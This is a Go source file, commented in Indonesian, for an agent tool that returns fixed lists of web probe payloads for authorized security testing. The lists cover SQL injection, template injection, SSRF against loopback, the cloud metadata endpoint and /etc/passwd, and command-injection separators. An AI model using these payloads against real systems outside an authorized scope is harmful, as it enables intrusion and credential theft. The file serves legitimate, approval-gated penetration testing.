package tools

// payload_craft (ticket #65): generator payload probe DASAR untuk
// pengecekan web terotorisasi. Tool kelas offensive PERTAMA di produksi
// (ADR 0001): butuh program scope proyek dimuat + persetujuan user —
// gateway menegakkan, tool ini tidak bisa dan tidak boleh mem-bypass.
//
// Determinis (aturan §6): input sama → payload sama. Korpus tetap,
// tanpa random, tanpa jam — hasilnya bisa dites dan dirujuk ulang.

import (
	"context"
	"fmt"
	"sort"
	"strings"

	"agent1337/internal/registry"
)

// payloadEntry satu payload probe: string + penanda keberhasilan yang
// harus dicari model di response + catatan singkat.
type payloadEntry struct {
	payload string
	marker  string
	note    string
}

// payloadCorpus korpus probe per kind — TETAP dan terbatas: ini alat
// verifikasi kerentanan yang diketahui, bukan generator exploit.
var payloadCorpus = map[string][]payloadEntry{
	"sqli": {
		{"' OR '1'='1' -- ", "baris/akses ekstra (auth bypass)", "tautan klasik boolean"},
		{"1 UNION SELECT NULL,NULL,NULL--", "kolom UNION cocok / error kolom", "ukuran UNION dicari bertahap"},
		{"1 AND SLEEP(5)--", "respons tertunda ±5 detik", "time-based (MySQL)"},
		{"1'; WAITFOR DELAY '0:0:5'--", "respons tertunda ±5 detik", "time-based (MSSQL)"},
	},
	"ssti": {
		{"{{7*7}}", "angka 49 di response", "Jinja2/Twig"},
		{"${7*7}", "angka 49 di response", "Java EL/Thymeleaf"},
		{"<%= 7*7 %>", "angka 49 di response", "ERB"},
		{"{{ 7 * '7' }}", "7777777 di response", "pembeda Jinja2 vs Twig"},
	},
	"ssrf": {
		{"http://127.0.0.1:80", "konten dari loopback", "USSRF klasik"},
		{"http://169.254.169.254/latest/meta-data/", "metadata instance cloud", "AWS/GCP metadata"},
		{"file:///etc/passwd", "root: di response", "wrapper file://"},
		{"http://[::1]:80", "konten dari loopback IPv6", "bypass filter IPv4"},
	},
	"cmd": {
		{"; id", "uid= di response", "separator perintah"},
		{"$(id)", "uid= di response", "substitusi command"},
		{"`id`", "uid= di response", "backtick"},
		{"| id", "uid= di response", "pipe"},
		{"&& id", "uid= di response", "chaining"},
		{"%3B+id", "uid= di response", "bentuk URL-encoded dari separator (untuk filter literal)"},
		{"%24%28id%29", "uid= di response", "bentuk URL-encoded dari substitusi"},
	},
}

// PayloadCraft mengembalikan definisi tool `payload_craft`.
func PayloadCraft() *registry.Tool {
	kinds := make([]string, 0, len(payloadCorpus))
	for k := range payloadCorpus {
		kinds = append(kinds, k)
	}
	// Enum manifest harus stabil → urutkan sekali di constructor.
	sort.Strings(kinds)

	return &registry.Tool{
		Name:        "payload_craft",
		Version:     "1.0.0",
		Category:    "utility",
		Kind:        registry.KindUtility,
		RiskLevel:   registry.RiskHigh,
		Offensive:   true, // kelas offensive (ADR 0001)
		InputKind:   registry.InputNone,
		Description: "Craft baseline probe payloads for authorized web checks — SQL injection, SSTI, SSRF, and OS command injection markers, each with the success marker to look for. The corpus is fixed and bounded: verification probes, not exploit generation. Offensive-class: requires the project's loaded program scope and operator approval. Use the payloads with web_vuln_probe/sql_inject/command_inject/ssti_eval against in-scope targets.",
		Params: []registry.Param{
			{Name: "kind", Type: registry.ParamEnum, Required: true, Enum: kinds,
				Description: "Payload family: sqli | ssti | ssrf | cmd"},
		},
		Run: runPayloadCraft,
	}
}

// runPayloadCraft mengembalikan korpus kind terpilih: setiap payload
// dengan marker keberhasilan — model yang memetakan ke target in-scope.
func runPayloadCraft(_ context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	kind, _ := in.Params["kind"].(string)
	entries, ok := payloadCorpus[kind]
	if !ok {
		known := make([]string, 0, len(payloadCorpus))
		for k := range payloadCorpus {
			known = append(known, k)
		}
		sort.Strings(known)
		return registry.Output{}, fmt.Errorf("kind %q tidak dikenal (pilihan: %s)", kind, strings.Join(known, ", "))
	}

	notes := make([]string, 0, len(entries))
	samples := make([]string, 0, len(entries))
	for _, e := range entries {
		notes = append(notes, fmt.Sprintf("`%s` — cari: %s (%s)", e.payload, e.marker, e.note))
		samples = append(samples, e.payload)
	}

	// Counter via emitter: TaskSummary membaca counter dari DB — yang
	// tidak di-emit tidak pernah sampai UI/model.
	ev.Counter("payloads", int64(len(entries)))

	return registry.Output{Summary: registry.SummarySpec{
		Tool:     "payload_craft",
		Status:   "ok",
		Counters: map[string]int64{"payloads": int64(len(entries))},
		Fields: map[string]any{
			"kind": kind,
		},
		Samples: samples,
		Notes:   notes,
	}}, nil
}
